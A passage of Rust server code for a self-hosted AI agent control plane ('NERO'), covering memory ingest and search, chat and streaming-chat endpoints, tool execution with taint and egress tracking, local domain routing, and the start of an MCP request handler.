    // on loopback, but cannot self-stamp privileged `User` or `Verified` trust levels.
    if !st.gateway.verify_admin_headers(&headers)
        && matches!(item.trust, MemoryTrust::User | MemoryTrust::Verified)
    {
        item.trust = MemoryTrust::Internal;
    }
    // Persist-first under serialized memory lock: item is NEVER visible in RAM before PG commits.
    let _mem_guard = st.memory_write_lock.lock().await;
    let plan = st.memory.prepare_ingest(item);
    st.pg
        .record_write(
            "ingest_memory",
            st.pg
                .persist_memory_item(plan.item(), plan.superseded_ids())
                .await,
        )
        .map_err(|e| {
            (
                StatusCode::SERVICE_UNAVAILABLE,
                Json(serde_json::json!({ "error": "pg_persistence_failed", "detail": e })),
            )
        })?;
    let saved = st.memory.commit_prepared(plan);
    if let Some(k) = idem_key {
        if let Ok(v) = serde_json::to_value(&saved) {
            st.idempotency
                .put_durable(&st.gateway, k, fp, StatusCode::CREATED, v)
                .await;
        }
    }
    Ok((StatusCode::CREATED, Json(saved)))
}

async fn search_memory(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<MemorySearchReq>,
) -> Result<Json<Vec<MemorySearchResult>>, (StatusCode, String)> {
    let choice = st.memory_choice_for(req.memory_area, None).await?;
    Ok(Json(st.memory.hybrid_search(
        &req.query,
        choice,
        &req.allowed_scopes,
        req.allow_private,
        None,
        req.limit,
    )))
}

async fn ppr_search_memory(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<MemorySearchReq>,
) -> Result<Json<Vec<MemorySearchResult>>, (StatusCode, String)> {
    let choice = st.memory_choice_for(req.memory_area, None).await?;
    Ok(Json(st.memory.multi_hop_ppr_search(
        &req.query,
        choice,
        &req.allowed_scopes,
        req.allow_private,
        req.limit,
    )))
}

async fn mask_observations(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<MaskObservationsReq>,
) -> Json<MaskedHistoryResult> {
    let masker = ObservationMasker::new(req.keep_recent, req.min_chars_to_mask);
    Json(masker.mask_trajectory(&req.observations, &st.artifacts))
}

async fn pack_claim_check(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<ClaimCheckReq>,
) -> (StatusCode, Json<PackedPayload>) {
    (
        StatusCode::CREATED,
        Json(
            st.artifacts
                .pack_for_temporal(&req.payload_text, req.content_type),
        ),
    )
}

async fn classify_reflex(Json(req): Json<ReflexReq>) -> Json<ReflexDecision> {
    Json(ReflexRouter::classify(&req.text))
}

async fn spawn_specialist(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<SpawnReq>,
) -> Result<(StatusCode, Json<EphemeralAgentSpec>), (StatusCode, String)> {
    st.spawner
        .spawn(SpawnParams {
            mission_id: req.mission_id,
            parent_agent: req.parent_agent,
            parent_depth: req.parent_depth,
            parent_tools: vec!["sandbox.*".to_string(), "memory.search".to_string()],
            parent_scopes: vec!["global".to_string(), "shared:agents".to_string()],
            parent_autonomy: AutonomyLevel::L3,
            parent_budget: MissionBudget::default(),
            specialist_role: req.specialist_role,
            requested_tools: req.requested_tools,
            requested_scopes: req.requested_scopes,
            requested_autonomy: req.requested_autonomy,
            requested_budget: MissionBudget {
                max_wall_time_seconds: req.ttl_seconds,
                max_llm_tokens: 250_000,
                max_tool_calls: 50,
            },
            success_criteria: req.success_criteria,
            ttl_seconds: req.ttl_seconds,
        })
        .map(|spec| (StatusCode::CREATED, Json(spec)))
        .map_err(|e| (StatusCode::BAD_REQUEST, e.to_string()))
}

async fn gpu_status(State(st): State<Arc<NeroControlPlane>>) -> Json<nero_contracts::GpuTelemetry> {
    Json(st.gpu.telemetry().await)
}

async fn gpu_hardware(State(st): State<Arc<NeroControlPlane>>) -> Json<HardwareGpuSample> {
    if let Some(sample) = st.fetch_hardware_gpu_sample().await {
        st.gpu.update_physical_sample(&sample).await;
        return Json(sample);
    }
    let tel = st.gpu.telemetry().await;
    let (sample_age_secs, stale) = st.gpu.physical_sensor_freshness().await;
    Json(HardwareGpuSample {
        nvidia_smi_available: false,
        gpu_name: tel.device_name,
        memory_total_mb: tel.total_vram_mb,
        memory_used_mb: tel.vram_used_mb,
        memory_free_mb: tel.total_vram_mb.saturating_sub(tel.vram_used_mb),
        temperature_c: tel.temperature_c,
        power_watts: tel.power_watts,
        utilization_pct: 0,
        driver_version: "container-virtual".to_string(),
        sample_age_secs,
        stale,
    })
}

async fn autonomous_chat(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<NeroChatReq>,
) -> Result<Response, (StatusCode, Json<serde_json::Value>)> {
    let started = std::time::Instant::now();
    let reflex = ReflexRouter::classify(&req.message);
    let profile = if req.profile.trim().is_empty() || req.profile == "auto" {
        if reflex.target_agent == "nero-rust-engineer" {
            "coder".to_string()
        } else if !reflex.requires_gpu {
            "reflex".to_string()
        } else {
            "general".to_string()
        }
    } else {
        req.profile.clone()
    };

    // Hydrate session history, compacted summary & cross-turn taint ONLY in Standard mode
    // (Ghost/Blackbox stay strictly stateless/volatile!)
    let choice = st
        .memory_choice_for(req.memory_area, req.session_id.as_deref())
        .await
        .map_err(json_error)?;
    let mut effective_history = req.history.clone();
    let mut compacted_summary: Option<String> = None;
    let mut session_initial_tainted = false;
    let active_session_id = if req.memory_mode.allows_memory_write() {
        req.session_id.clone()
    } else {
        None
    };
    if let Some(ref sid) = active_session_id {
        if let Some(sess) = st.harness.sessions.get(sid) {
            session_initial_tainted = sess.is_tainted();
            compacted_summary = sess.compacted_summary;
            if effective_history.is_empty() {
                effective_history = sess
                    .events
                    .into_iter()
                    .filter(|e| e.role == "user" || e.role == "assistant")
                    .map(|e| EphemeralTurn {
                        role: e.role,
                        content: e.content,
                        reasoning_content: e.reasoning_content,
                        memory_area: Some(choice),
                    })
                    .collect();
            }
        }
    }

    let run_id = Uuid::new_v4().to_string();
    let turn = run_agent_turn(
        AgentTurnInput {
            run_id: &run_id,
            profile: &profile,
            routed_agent: &reflex.target_agent,
            message: &req.message,
            history: &effective_history,
            compacted_summary: compacted_summary.as_deref(),
            access: MemoryAccess {
                mode: req.memory_mode,
                choice,
            },
            enable_tools: req.enable_tools,
            active_skills: &req.active_skills,
            reasoning_effort: req.reasoning_effort.as_deref(),
            temperature: req.temperature,
            max_tokens: req.max_tokens,
            max_tool_rounds: 4,
            initial_tainted: session_initial_tainted,
            version: VERSION,
        },
        &st.router,
        &st.harness.hooks,
        &st.gateway,
        &st.harness.tools,
        &st.memory,
        &st.harness.skills,
    )
    .await
    .map_err(json_error);
    st.store_unsaved_memories().await;
    let turn = turn?;

    let latency_ms = started.elapsed().as_millis() as u64;
    let fallback_tps = if latency_ms > 0 {
        (turn.completion_tokens as f64) / (latency_ms as f64 / 1000.0)
    } else {
        0.0
    };
    let tps = turn.timings_tps.unwrap_or(fallback_tps);
    let tps_rounded = (tps * 100.0).round() / 100.0;

    // STRICT MEMORY ISOLATION & PERSIST-FIRST WRITE-THROUGH:
    // Only `MemoryMode::Standard` persists episodes, SessionLogStore, PG19, telemetry, and Phoenix OTLP traces!
    // RAM is mutated ONLY AFTER PostgreSQL commits under a per-session / memory async lock.
    // `SecretReadOnly` ("Ghost") & `Detached` ("Blackbox") leave ZERO server-side traces or writes.
    let mut session_storage = "not_requested";
    let mut memory_persisted = false;
    if req.memory_mode.allows_memory_write() {
        if let Some(ref sid) = active_session_id {
            session_storage = "failed";
            let _sess_lock = st.harness.sessions.lock_session(sid).await;
            if let Some(next_sess) = st.harness.sessions.prepare_append_events(
                sid,
                vec![
                    SessionEventInput {
                        role: "user".to_string(),
                        content: req.message.clone(),
                        ..SessionEventInput::default()
                    },
                    SessionEventInput {
                        role: "assistant".to_string(),
                        content: turn.reply.clone(),
                        memory_citations: turn.memory_citations.clone(),
                        reasoning_content: turn.reasoning_content.clone(),
                        tainted: turn.tainted,
                        ..SessionEventInput::default()
                    },
                ],
            ) {
                let write = st.pg.upsert_session(&next_sess).await;
                if st.pg.record_write("chat_session", write).is_ok() {
                    st.harness.sessions.commit(next_sess);
                    session_storage = if st.pg.is_configured() {
                        "postgres"
                    } else {
                        "volatile"
                    };
                }
            }
        }
        let mut episode = MemoryItem::new(
            MemoryKind::Episode,
            format!("chat:{profile}"),
            format!(
                "User: {} | NERO: {}",
                req.message,
                turn.reply.chars().take(240).collect::<String>()
            ),
            MemoryTrust::User,
        );
        episode.source_type = "chat".to_string();
        episode.source_ref = format!("agent:{}", reflex.target_agent);
        episode.area = choice.saves_as();
        {
            let _mem_lock = st.memory_write_lock.lock().await;
            let plan = st.memory.prepare_ingest(episode);
            let write = st
                .pg
                .persist_memory_item(plan.item(), plan.superseded_ids())
                .await;
            if st.pg.record_write("chat_episode", write).is_ok() {
                let _ = st.memory.commit_prepared(plan);
                memory_persisted = true;
            }
        }

        st.observability.record_ai_sample(AiTelemetryPoint {
            recorded_at: Timestamp::now(),
            event_kind: "chat".to_string(),
            profile: profile.clone(),
            routed_agent: reflex.target_agent.clone(),
            latency_ms,
            prompt_tokens: turn.prompt_tokens,
            completion_tokens: turn.completion_tokens,
            tokens_per_sec: tps_rounded,
            memory_citations: turn.memory_citations.len(),
            success: true,
        });
        let span_name = format!("nero.chat.{profile}");
        st.observability
            .emit_openinference_span(OpenInferenceSpan {
                span_name: &span_name,
                openinference_kind: "LLM",
                model_name: &profile,
                memory_area: choice,
                input_preview: &req.message,
                output_preview: &turn.reply,
                latency_ms,
                prompt_tokens: turn.prompt_tokens,
                completion_tokens: turn.completion_tokens,
            })
            .await;
    }

    let body = Json(serde_json::json!({
        "reply": turn.reply,
        "profile": profile,
        "routed_agent": reflex.target_agent,
        "memory_mode": req.memory_mode,
        "memory_area": choice,
        "memory_read": req.memory_mode.allows_memory_read(),
        "memory_persisted": memory_persisted,
        "session_storage": session_storage,
        "tainted": turn.tainted,
        "memory_count_after": st.memory.list_items().len(),
        "memory_citations": turn.memory_citations,
        "prompt_tiers": turn.prompt_tiers,
        "parallel_batches": turn.parallel_batches,
        "runaway_breaks": turn.runaway_breaks,
        "tool_traces": turn.tool_traces,
        "session_id": active_session_id,
        "latency_ms": latency_ms,
        "tokens_per_sec": tps_rounded,
        "usage": turn.raw_usage,
    }));

    let mut resp = body.into_response();
    let hdrs = resp.headers_mut();
    hdrs.insert(
        "x-nero-memory-mode",
        HeaderValue::from_static(req.memory_mode.as_str()),
    );
    hdrs.insert(
        "x-nero-memory-read",
        HeaderValue::from_static(if req.memory_mode.allows_memory_read() {
            "true"
        } else {
            "false"
        }),
    );
    hdrs.insert(
        "x-nero-memory-persisted",
        HeaderValue::from_static(if memory_persisted { "true" } else { "false" }),
    );
    if !req.memory_mode.allows_memory_write() {
        hdrs.insert(
            header::CACHE_CONTROL,
            HeaderValue::from_static("no-store, no-cache, max-age=0"),
        );
    }
    Ok(resp)
}

/// Real Server-Sent Events (SSE) streaming chat (`POST /api/v1/chat/stream`).
/// Emits `meta` (tier prefix SHA + mode), `tool_trace` events, `delta` reply chunks, and `done`
/// while preserving identical Ghost (`secret_readonly`) & Blackbox (`detached`) zero-write isolation.
async fn autonomous_chat_stream(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<NeroChatReq>,
) -> Result<Response, (StatusCode, Json<serde_json::Value>)> {
    let started = std::time::Instant::now();
    let reflex = ReflexRouter::classify(&req.message);
    let profile = if req.profile.trim().is_empty() || req.profile == "auto" {
        if reflex.target_agent == "nero-rust-engineer" {
            "coder".to_string()
        } else if !reflex.requires_gpu {
            "reflex".to_string()
        } else {
            "general".to_string()
        }
    } else {
        req.profile.clone()
    };

    let choice = st
        .memory_choice_for(req.memory_area, req.session_id.as_deref())
        .await
        .map_err(json_error)?;
    let mut effective_history = req.history.clone();
    let mut compacted_summary: Option<String> = None;
    let mut session_initial_tainted = false;
    let active_session_id = if req.memory_mode.allows_memory_write() {
        req.session_id.clone()
    } else {
        None
    };
    if let Some(ref sid) = active_session_id {
        if let Some(sess) = st.harness.sessions.get(sid) {
            session_initial_tainted = sess.is_tainted();
            compacted_summary = sess.compacted_summary;
            if effective_history.is_empty() {
                effective_history = sess
                    .events
                    .into_iter()
                    .filter(|e| e.role == "user" || e.role == "assistant")
                    .map(|e| EphemeralTurn {
                        role: e.role,
                        content: e.content,
                        reasoning_content: e.reasoning_content,
                        memory_area: Some(choice),
                    })
                    .collect();
            }
        }
    }

    let persisted = req.memory_mode.allows_memory_write();
    let mode_for_hdr = req.memory_mode;
    let (tx, rx) = tokio::sync::mpsc::channel::<Result<SseEvent, Infallible>>(64);

    let st_bg = Arc::clone(&st);
    let msg_bg = req.message.clone();
    let prof_bg = profile.clone();
    let agent_bg = reflex.target_agent.clone();
    let skills_bg = req.active_skills.clone();
    let effort_bg = req.reasoning_effort.clone();
    let temp_bg = req.temperature;
    let max_tok_bg = req.max_tokens;
    let enable_tools_bg = req.enable_tools;

    tokio::spawn(async move {
        let _ = tx
            .send(Ok(SseEvent::default().event("status").data(
                serde_json::json!({
                    "stage": "running",
                    "profile": prof_bg,
                    "routed_agent": agent_bg,
                    "memory_mode": mode_for_hdr.as_str(),
                    "memory_area": choice,
                })
                .to_string(),
            )))
            .await;

        let run_id = Uuid::new_v4().to_string();
        match run_agent_turn(
            AgentTurnInput {
                run_id: &run_id,
                profile: &prof_bg,
                routed_agent: &agent_bg,
                message: &msg_bg,
                history: &effective_history,
                compacted_summary: compacted_summary.as_deref(),
                access: MemoryAccess {
                    mode: mode_for_hdr,
                    choice,
                },
                enable_tools: enable_tools_bg,
                active_skills: &skills_bg,
                reasoning_effort: effort_bg.as_deref(),
                temperature: temp_bg,
                max_tokens: max_tok_bg,
                max_tool_rounds: 4,
                initial_tainted: session_initial_tainted,
                version: VERSION,
            },
            &st_bg.router,
            &st_bg.harness.hooks,
            &st_bg.gateway,
            &st_bg.harness.tools,
            &st_bg.memory,
            &st_bg.harness.skills,
        )
        .await
        {
            Ok(turn) => {
                let latency_ms = started.elapsed().as_millis() as u64;
                let fallback_tps = if latency_ms > 0 {
                    (turn.completion_tokens as f64) / (latency_ms as f64 / 1000.0)
                } else {
                    0.0
                };
                let tps_rounded =
                    ((turn.timings_tps.unwrap_or(fallback_tps)) * 100.0).round() / 100.0;

                let mut session_storage = "not_requested";
                let mut memory_saved = false;
                if persisted {
                    if let Some(ref sid) = active_session_id {
                        session_storage = "failed";
                        // Persist-first under per-session async lock: never visible in RAM before PG commits,
                        // and concurrent appends/compactions on the same session never clobber each other.
                        let _sess_lock = st_bg.harness.sessions.lock_session(sid).await;
                        if let Some(next_sess) = st_bg.harness.sessions.prepare_append_events(
                            sid,
                            vec![
                                SessionEventInput {
                                    role: "user".to_string(),
                                    content: msg_bg.clone(),
                                    ..SessionEventInput::default()
                                },
                                SessionEventInput {
                                    role: "assistant".to_string(),
                                    content: turn.reply.clone(),
                                    memory_citations: turn.memory_citations.clone(),
                                    reasoning_content: turn.reasoning_content.clone(),
                                    tainted: turn.tainted,
                                    ..SessionEventInput::default()
                                },
                            ],
                        ) {
                            let write = st_bg.pg.upsert_session(&next_sess).await;
                            if st_bg.pg.record_write("stream_session", write).is_ok() {
                                st_bg.harness.sessions.commit(next_sess);
                                session_storage = if st_bg.pg.is_configured() {
                                    "postgres"
                                } else {
                                    "volatile"
                                };
                            }
                        }
                    }
                    let mut episode = MemoryItem::new(
                        MemoryKind::Episode,
                        format!("chat:{prof_bg}"),
                        format!(
                            "User: {} | NERO: {}",
                            msg_bg,
                            turn.reply.chars().take(240).collect::<String>()
                        ),
                        MemoryTrust::User,
                    );
                    episode.source_type = "chat".to_string();
                    episode.source_ref = format!("agent:{agent_bg}");
                    episode.area = choice.saves_as();
                    {
                        let _mem_lock = st_bg.memory_write_lock.lock().await;
                        let plan = st_bg.memory.prepare_ingest(episode);
                        let write = st_bg
                            .pg
                            .persist_memory_item(plan.item(), plan.superseded_ids())
                            .await;
                        if st_bg.pg.record_write("stream_episode", write).is_ok() {
                            let _ = st_bg.memory.commit_prepared(plan);
                            memory_saved = st_bg.pg.is_configured();
                        }
                    }
                    st_bg.observability.record_ai_sample(AiTelemetryPoint {
                        recorded_at: Timestamp::now(),
                        event_kind: "chat_stream".to_string(),
                        profile: prof_bg.clone(),
                        routed_agent: agent_bg.clone(),
                        latency_ms,
                        prompt_tokens: turn.prompt_tokens,
                        completion_tokens: turn.completion_tokens,
                        tokens_per_sec: tps_rounded,
                        memory_citations: turn.memory_citations.len(),
                        success: true,
                    });
                }

                let _ = tx
                    .send(Ok(SseEvent::default().event("meta").data(
                        serde_json::json!({
                            "profile": prof_bg,
                            "routed_agent": agent_bg,
                            "memory_mode": mode_for_hdr.as_str(),
                            "memory_area": choice,
                            "memory_read": mode_for_hdr.allows_memory_read(),
                            "memory_persisted": memory_saved,
                            "session_storage": session_storage,
                            "prompt_tiers": turn.prompt_tiers,
                            "parallel_batches": turn.parallel_batches,
                            "runaway_breaks": turn.runaway_breaks,
                        })
                        .to_string(),
                    )))
                    .await;

                for tr in &turn.tool_traces {
                    let _ = tx
                        .send(Ok(SseEvent::default().event("tool_trace").data(
                            serde_json::to_string(tr).unwrap_or_else(|_| "{}".to_string()),
                        )))
                        .await;
                }

                // Stream reply smoothly in word-preserving chunks
                let chars: Vec<char> = turn.reply.chars().collect();
                for chunk in chars.chunks(36) {
                    let piece: String = chunk.iter().collect();
                    let _ = tx
                        .send(Ok(SseEvent::default()
                            .event("delta")
                            .data(serde_json::json!({ "text": piece }).to_string())))
                        .await;
                }

                let _ = tx
                    .send(Ok(SseEvent::default().event("done").data(
                        serde_json::json!({
                            "reply": turn.reply,
                            "profile": prof_bg,
                            "routed_agent": agent_bg,
                            "memory_mode": mode_for_hdr,
                            "memory_area": choice,
                            "memory_read": mode_for_hdr.allows_memory_read(),
                            "memory_persisted": memory_saved,
                            "session_storage": session_storage,
                            "memory_count_after": st_bg.memory.list_items().len(),
                            "memory_citations": turn.memory_citations,
                            "prompt_tiers": turn.prompt_tiers,
                            "parallel_batches": turn.parallel_batches,
                            "runaway_breaks": turn.runaway_breaks,
                            "tool_traces": turn.tool_traces,
                            "session_id": active_session_id,
                            "latency_ms": latency_ms,
                            "tokens_per_sec": tps_rounded,
                        })
                        .to_string(),
                    )))
                    .await;
            }
            Err((code, err_msg)) => {
                let _ = tx
                    .send(Ok(SseEvent::default().event("error").data(
                        serde_json::json!({
                            "status": code.as_u16(),
                            "error": err_msg,
                        })
                        .to_string(),
                    )))
                    .await;
            }
        }
    });

    let sse = Sse::new(ReceiverStream::new(rx)).keep_alive(KeepAlive::default());
    let mut resp = sse.into_response();
    let hdrs = resp.headers_mut();
    hdrs.insert(
        "x-nero-memory-mode",
        HeaderValue::from_static(mode_for_hdr.as_str()),
    );
    hdrs.insert(
        "x-nero-memory-read",
        HeaderValue::from_static(if mode_for_hdr.allows_memory_read() {
            "true"
        } else {
            "false"
        }),
    );
    // Streaming response headers precede the write. Only the final events can confirm it.
    if !persisted {
        hdrs.insert("x-nero-memory-persisted", HeaderValue::from_static("false"));
        hdrs.insert(
            header::CACHE_CONTROL,
            HeaderValue::from_static("no-store, no-cache, max-age=0"),
        );
    }
    Ok(resp)
}

async fn harness_wasm_run(Json(req): Json<WasmExecRequest>) -> Json<WasmExecResult> {
    Json(execute_wasm_sandbox(&req))
}

/// The domain of the addresses on this computer. Browsers find `*.localhost` by themselves.
pub(crate) fn local_domain() -> String {
    std::env::var("NERO_LOCAL_DOMAIN")
        .ok()
        .and_then(|name| valid_domain(&name))
        .unwrap_or_else(|| "nero.localhost".to_string())
}

/// The name in small letters when it has two parts or more. A single word such as `com` would let
/// every site of that ending call the MCP endpoint.
fn valid_domain(name: &str) -> Option<String> {
    let name = name.trim().to_ascii_lowercase();
    let part = |part: &str| {
        !part.is_empty() && part.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
    };
    (name.contains('.') && name.split('.').all(part)).then_some(name)
}

async fn local_domains_handler() -> Json<serde_json::Value> {
    let domain = local_domain();
    Json(serde_json::json!({
        "base_domain": &domain,
        "proxy_bind": "127.0.0.1:8080",
        "scope": "local_loopback_only_127_0_0_1",
        "routes": [
            { "host": format!("{domain}:8080"), "url": format!("http://{domain}:8080"), "fallback": "http://127.0.0.1:8000/site", "service": "Public Product, Benchmarks & Wiki Site (EN/IT)" },
            { "host": format!("app.{domain}:8080"), "url": format!("http://app.{domain}:8080"), "fallback": "http://127.0.0.1:8000/", "service": "NERO Mission Control (Standard, Ghost & Blackbox)" },
            { "host": format!("api.{domain}:8080"), "url": format!("http://api.{domain}:8080"), "fallback": "http://127.0.0.1:8000/api/v1/health", "service": "Control Plane REST, OpenAI /v1 & MCP /mcp" },
            { "host": format!("grafana.{domain}:8080"), "url": format!("http://grafana.{domain}:8080"), "fallback": "http://127.0.0.1:3000", "service": "Grafana OSS Dashboards (PG19 + VictoriaMetrics)" },
            { "host": format!("metrics.{domain}:8080"), "url": format!("http://metrics.{domain}:8080/vmui"), "fallback": "http://127.0.0.1:8428/vmui", "service": "VictoriaMetrics TSDB (MetricsQL)" },
            { "host": format!("traces.{domain}:8080"), "url": format!("http://traces.{domain}:8080"), "fallback": "http://127.0.0.1:6006", "service": "Arize Phoenix OpenInference Traces" },
            { "host": format!("vector.{domain}:8080"), "url": format!("http://vector.{domain}:8080/dashboard"), "fallback": "http://127.0.0.1:6333/dashboard", "service": "Qdrant 100% Rust Vector DB" },
            { "host": format!("search.{domain}:8080"), "url": format!("http://search.{domain}:8080"), "fallback": "http://127.0.0.1:8888", "service": "SearXNG Private Web Search" },
            { "host": format!("llm.{domain}:8080"), "url": format!("http://llm.{domain}:8080"), "fallback": "http://127.0.0.1:8088", "service": "Basalt v0.12.0 RTX 5070 Ti Engine" },
            { "host": format!("voice.{domain}:8080"), "url": format!("http://voice.{domain}:8080"), "fallback": "http://127.0.0.1:8093", "service": "NERO Voice (Qwen3-TTS + Faster Whisper)" }
        ]
    }))
}

async fn harness_capabilities(
    State(st): State<Arc<NeroControlPlane>>,
) -> Result<Json<serde_json::Value>, (StatusCode, String)> {
    let choice = st.memory_choice().await?;
    let searxng_reachable = st.harness.tools.probe_searxng().await;
    Ok(Json(serde_json::json!({
        "name": "NERO Native Rust Harness (Hermes x DeepSeek x Best-of-Harnesses Synthesis)",
        "version": VERSION,
        "architecture": "3-Tier KV-Cacheable Prompt Compiler (SOUL.md) + DeepSeek reasoning_content Passthrough & Effort Control + Parallel Read-Only Tool Fan-Out + Runaway Guard + Append-Only Session Fork/Compact/ShareGPT + Hermes Autonomous skill_create + 9 Hooks + Zero-Trust OPA/PG19/Valkey + Cron Scheduler",
        "synthesis_features": [
            "hermes:3_tier_prompt_compiler_soul_md",
            "hermes:autonomous_skill_create_and_compaction",
            "hermes:sharegpt_trajectory_export_and_cron",
            "deepseek_dsh:interleaved_reasoning_content_and_effort",
            "deepseek_dsh:append_only_session_log_and_fork",
            "best_of_harnesses:parallel_ro_tools_runaway_guard_and_llms_txt",
            "nero_os:pg19_force_rls_and_ghost_blackbox_zero_audit"
        ],
        "memory_modes": [
            { "id": "standard", "label": "Standard", "reads_memory": true, "writes_memory": true, "emits_traces": true },
            { "id": "secret_readonly", "label": "Ghost (Secret Read-Only)", "reads_memory": true, "writes_memory": false, "emits_traces": false },
            { "id": "detached", "label": "Blackbox (Completely Detached)", "reads_memory": false, "writes_memory": false, "emits_traces": false }
        ],
        "web_access": {
            "https_client": "reqwest 0.12 (rustls-tls) + hard Anti-SSRF guard",
            "searxng_url": st.harness.tools.searxng_url(),
            "searxng_reachable": searxng_reachable,
            "fallback_search": "Wikipedia HTTPS API when SearXNG offline",
            "browser_automation": "not_running_in_container (external Playwright MCP optional)"
        },
        "tools": st.harness.tools.list_tool_descriptors(),
        "hooks": st.harness.hooks.list(),
        "skills": st.harness.skills.list(),
        "mcp_servers": st.harness.tools.list_mcp_servers(),
        "sessions": st.harness.sessions.list_for(choice),
        "schedules": st.harness.scheduler.list(),
        "builtin_mcp_endpoint": "/mcp",
        "llms_txt_endpoint": "/llms.txt"
    })))
}

async fn harness_list_disk_skills(
    State(st): State<Arc<NeroControlPlane>>,
) -> Json<serde_json::Value> {
    Json(serde_json::json!({
        "skills_dir": st.harness.skills.root_dir(),
        "items": st.harness.skills.list(),
    }))
}

async fn harness_list_mcp_servers(
    State(st): State<Arc<NeroControlPlane>>,
) -> Json<Vec<McpServerConfig>> {
    Json(st.harness.tools.list_mcp_servers())
}

async fn harness_register_mcp_server(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(cfg): Json<McpServerConfig>,
) -> Result<(StatusCode, Json<McpServerConfig>), StatusCode> {
    if !st.gateway.verify_admin_headers(&headers) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    st.harness.tools.register_mcp_server(cfg.clone());
    Ok((StatusCode::CREATED, Json(cfg)))
}

async fn harness_execute_tool(
    State(st): State<Arc<NeroControlPlane>>,
    Json(req): Json<ExecuteToolReq>,
) -> Result<Json<ToolDispatchResult>, (StatusCode, String)> {
    let choice = st
        .memory_choice_for(req.memory_area, req.session_id.as_deref())
        .await?;
    let egress = ToolExecutor::is_egress_tool(&req.tool_name, &req.arguments);
    let flow_key = req
        .session_id
        .as_deref()
        .map(|s| format!("sess:{s}"))
        .unwrap_or_else(|| "direct:default".to_string());

    // Server-side dataflow tracking across consecutive `/tools/execute` calls.
    // Includes a monotonic process-wide `direct:global` watermark so rotating `session_id`
    // or switching to `MemoryMode::Detached` cannot launder private data to external egress!
    // (`Ghost` and `Blackbox` still NEVER write to memory, dataflow state, audit, or PG.)
    let (global_tainted, global_private) = st
        .direct_exec_dataflow
        .read()
        .unwrap_or_else(|e| e.into_inner())
        .get("direct:global")
        .copied()
        .unwrap_or((false, false));

    let (cur_tainted, cur_private) = match req.memory_mode {
        MemoryMode::Standard => {
            let (mut t, mut p) = st
                .direct_exec_dataflow
                .read()
                .unwrap_or_else(|e| e.into_inner())
                .get(&flow_key)
                .copied()
                .unwrap_or((false, false));
            t |= global_tainted;
            p |= global_private;
            if let Some(ref sid) = req.session_id {
                if st.harness.sessions.get(sid).is_some_and(|s| s.is_tainted()) {
                    t = true;
                }
            }
            (t, p)
        }
        MemoryMode::SecretReadOnly => (global_tainted, true),
        MemoryMode::Detached => (global_tainted, global_private),
    };

    let dispatch_req = ToolDispatchRequest {
        run_id: Uuid::new_v4().to_string(),
        step_index: 0,
        agent_name: req.agent_name,
        autonomy: AutonomyLevel::L3,
        model_variant: nero_contracts::AlignmentVariant::Uncensored,
        tool_name: req.tool_name.clone(),
        risk_class: ToolExecutor::risk_class_for(&req.tool_name),
        target_project: "nero-ai".to_string(),
        target_environment: "sandbox".to_string(),
        arguments: req.arguments,
        mcp_server_id: None,
        mcp_descriptor_sha256: None,
        tainted: cur_tainted,
        read_private_data: cur_private,
        egress,
        allowed_tools: Vec::new(),
    };

    let res = dispatch_and_execute_tool(
        &st.harness.hooks,
        &st.gateway,
        &st.harness.tools,
        &st.memory,
        &st.harness.skills,
        MemoryAccess {
            mode: req.memory_mode,
            choice,
        },
        &dispatch_req,
    )
    .await;
    st.store_unsaved_memories().await;

    if req.memory_mode.allows_telemetry_persist() {
        if res.allowed {
            let norm = dispatch_req
                .tool_name
                .trim()
                .to_ascii_lowercase()
                .replace('.', "_");
            let newly_private = matches!(
                norm.as_str(),
                "memory_search" | "session_search" | "workspace_read"
            );
            let newly_tainted = matches!(norm.as_str(), "web_search" | "web_fetch")
                || (matches!(norm.as_str(), "mcp_call" | "mcp_list_tools")
                    && dispatch_req.arguments["server_id"]
                        .as_str()
                        .unwrap_or("nero-local")
                        != "nero-local");
            if newly_private || newly_tainted {
                let mut g = st
                    .direct_exec_dataflow
                    .write()
                    .unwrap_or_else(|e| e.into_inner());
                let entry = g.entry(flow_key).or_insert((false, false));
                entry.0 |= newly_tainted;
                entry.1 |= newly_private;
                let global_entry = g
                    .entry("direct:global".to_string())
                    .or_insert((false, false));
                global_entry.0 |= newly_tainted;
                global_entry.1 |= newly_private;
            }
        }
        st.observability.record_hook_eval(!res.allowed);
        let dec = if res.allowed {
            PolicyDecisionKind::Allow
        } else {
            PolicyDecisionKind::Deny
        };
        let _ = st
            .pg
            .append_audit_event(
                &format!("agent:{}", dispatch_req.agent_name),
                &dispatch_req.run_id,
                &dispatch_req.tool_name,
                dispatch_req.risk_class,
                cur_tainted,
                dec,
                &res.reason,
                "harness-exec",
            )
            .await;
    }
    Ok(Json(res))
}

/// Built-in Streamable HTTP MCP JSON-RPC 2.0 Server (`POST /mcp`, MCP 2026-07-28 Hardened).
/// Enforces DNS-rebinding `Origin` validation (HTTP 403) and stateless transport (HTTP 400 on legacy `Mcp-Session-Id`).
async fn mcp_jsonrpc_handler(
    State(st): State<Arc<NeroControlPlane>>,
    headers: HeaderMap,
    Json(body): Json<serde_json::Value>,
) -> Response {
    if headers.contains_key("mcp-session-id") {
        return (
            StatusCode::BAD_REQUEST,
            Json(serde_json::json!({
                "jsonrpc": "2.0",
                "error": { "code": -32600, "message": "legacy Mcp-Session-Id rejected (MCP 2026-07-28 stateless transport)" }
            })),
        )
            .into_response();
    }
    if let Some(origin) = headers.get(header::ORIGIN).and_then(|v| v.to_str().ok()) {
        if !is_allowed_local_mcp_origin(origin) {
            return (
                StatusCode::FORBIDDEN,
                Json(serde_json::json!({
                    "jsonrpc": "2.0",
                    "error": { "code": -32001, "message": format!("forbidden MCP Origin '{origin}' (DNS rebinding guard)") }
                })),
            )
                .into_response();
        }
    }

    // Another program that uses NERO gets what the operator chose, and cannot ask for more.
    let choice = match st.memory_choice().await {
        Ok(choice) => choice,
        Err(refusal) => return refusal.into_response(),
    };
    let id = body.get("id").cloned().unwrap_or(serde_json::Value::Null);
    let method = body["method"].as_str().unwrap_or_default();

    let payload = match method {
        "initialize" => serde_json::json!({
            "jsonrpc": "2.0",
            "id": id,
            "result": {
